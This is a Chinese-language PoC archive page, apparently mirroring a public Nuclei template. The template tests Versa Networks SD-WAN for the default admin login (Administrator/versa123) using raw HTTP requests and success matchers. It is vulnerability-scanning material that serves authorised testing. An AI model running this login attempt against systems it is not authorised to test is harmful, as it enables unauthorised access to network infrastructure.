---
title: 'versa-default-login: Versa Networks SD-WAN Application Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Versa Networks SD-WAN Application
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/versa/versa-default-login.yaml
biupoc_url: https://poc.biu.life/ti/lBsRK9PIfNBBAFL9oGD1-CErcRRDaRZ3sGUWMgbOk_i_4-af9LeKJpoDPQqqC-z8dwyHhEAmBOqnSJmo0l03PJWhHcS_Ux4EXnufER0wECtcQBJ2
references:
- https://support.versa-networks.com/support/solutions/articles/23000022646-how-to-change-default-accounts-and-credentials-in-versa-sdwan
- https://support.versa-networks.com/support/solutions/articles/23000010329-versa-flexvnf-user-management
- https://support.versa-networks.com/support/solutions/articles/23000010125-changing-default-password-of-versa-director
- https://academy.versa-networks.com/wp-content/uploads/2022/05/Lab-Versa-Director-User-Interface.pdf
- https://layer3life.wordpress.com/2021/10/20/sdwan-versa-building-a-lab-wip/
- https://www.networktcpip.com/post/versa-sd-wan-flexvnf-notes-5
- https://docs.versa-networks.com/Secure_SD-WAN/02_Configuration_from_Concerto/SD-WAN_Configuration_(Releases_13.1.1_and_Later)/Configure_SD-WAN_User_and_Device_Authentication
- https://academy.versa-networks.com/videos/versa-operating-system-password-recovery/
---

# versa-default-login: Versa Networks SD-WAN Application Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lBsRK9PIfNBBAFL9oGD1-CErcRRDaRZ3sGUWMgbOk_i_4-af9LeKJpoDPQqqC-z8dwyHhEAmBOqnSJmo0l03PJWhHcS_Ux4EXnufER0wECtcQBJ2) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Versa Networks SD-WAN Application
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Versa Networks SD-WAN application default admin credentials were discovered.

## PoC

```yaml
id: versa-default-login

info:
  name: Versa Networks SD-WAN Application Default Login
  author: davidmckennirey
  severity: high
  description: Versa Networks SD-WAN application default admin credentials were discovered.
  reference:
    - https://versa-networks.com/products/sd-wan.php
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
  tags: default-login,versa,sdwan,vuln

http:
  - raw:
      - |
        GET /versa/login.html HTTP/1.1
        Host: {{Hostname}}
        Accept-Encoding: gzip, deflate
      - |
        POST /versa/login HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{user}}&password={{pass}}&sso=systemRadio

    attack: pitchfork
    payloads:
      user:
        - Administrator
      pass:
        - versa123

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - 'status_code_2 == 302'
          - "contains(tolower(header_2), 'jsessionid')"
          - "contains(tolower(header_2), 'location: /versa/index.html')"
        condition: and

      - type: dsl
        dsl:
          - "contains(tolower(header_2), '/login?error=true')"
          - "contains(tolower(header_2), '/login?tokenmissingerror=true')"
        negative: true
# digest: 4a0a0047304502210083cb49b99922f75f03d03772e225551bf1e102dfcafefa8f75a91478956e7249022000ba66eece4bd1650a1593d532c6efb7da299914c2d0ae268174068b23be7986:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_versa-default-login-versa-networks-sd-wan-application-default-login.yaml`](../../pocs/2025/2025_versa-default-login-versa-networks-sd-wan-application-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/versa/versa-default-login.yaml
- https://support.versa-networks.com/support/solutions/articles/23000022646-how-to-change-default-accounts-and-credentials-in-versa-sdwan
- https://support.versa-networks.com/support/solutions/articles/23000010329-versa-flexvnf-user-management
- https://support.versa-networks.com/support/solutions/articles/23000010125-changing-default-password-of-versa-director
- https://academy.versa-networks.com/wp-content/uploads/2022/05/Lab-Versa-Director-User-Interface.pdf
- https://layer3life.wordpress.com/2021/10/20/sdwan-versa-building-a-lab-wip/
- https://www.networktcpip.com/post/versa-sd-wan-flexvnf-notes-5
- https://docs.versa-networks.com/Secure_SD-WAN/02_Configuration_from_Concerto/SD-WAN_Configuration_(Releases_13.1.1_and_Later)/Configure_SD-WAN_User_and_Device_Authentication
- https://academy.versa-networks.com/videos/versa-operating-system-password-recovery/
